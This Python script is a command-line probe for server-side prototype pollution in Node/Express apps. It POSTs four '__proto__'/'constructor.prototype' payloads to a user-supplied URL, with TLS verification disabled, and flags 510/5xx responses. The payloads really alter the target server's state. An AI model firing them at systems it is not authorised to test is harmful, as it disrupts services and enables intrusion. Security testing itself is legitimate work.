#!/usr/bin/env python3
# Approach referenced from Arsenal (GPL-3.0); implementation original (clean-room).
"""Server-side prototype pollution (SSPP) probe. Sends crafted JSON whose keys
pollute Object.prototype; a Node/Express target that then mis-serialises a
following request commonly answers HTTP 510 (or a fresh 5xx) — the tell.
Pure stdlib; importable core + thin CLI."""
from __future__ import annotations

import argparse
import json
import ssl
import urllib.request


def sspp_payloads() -> list[dict]:
    """JSON bodies that attempt prototype pollution via common vectors."""
    return [
        {"__proto__": {"status": 510}},
        {"constructor": {"prototype": {"status": 510}}},
        {"__proto__": {"json spaces": 10}},
        {"__proto__": {"content-type": "application/json; charset=utf-7"}},
    ]


def detect_sspp(baseline_status: int, polluted_status: int) -> bool:
    """True when pollution flips a healthy baseline into the 510/5xx tell."""
    if baseline_status >= 500:
        return False
    return polluted_status == 510 or polluted_status >= 500


def _post(url: str, body: dict, timeout: float = 10.0) -> int:
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, method="POST",
                                 headers={"Content-Type": "application/json",
                                          "User-Agent": "amaterasu/sspp-probe"})
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code


def main() -> int:
    ap = argparse.ArgumentParser(description="Server-side prototype pollution probe.")
    ap.add_argument("url", help="JSON endpoint that accepts a POST body")
    a = ap.parse_args()
    baseline = _post(a.url, {"amaterasu": "baseline"})
    hits = []
    for p in sspp_payloads():
        polluted = _post(a.url, p)
        if detect_sspp(baseline, polluted):
            hits.append({"payload": p, "baseline": baseline, "polluted": polluted})
    print(json.dumps({"endpoint": a.url, "baseline_status": baseline, "hits": hits}, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
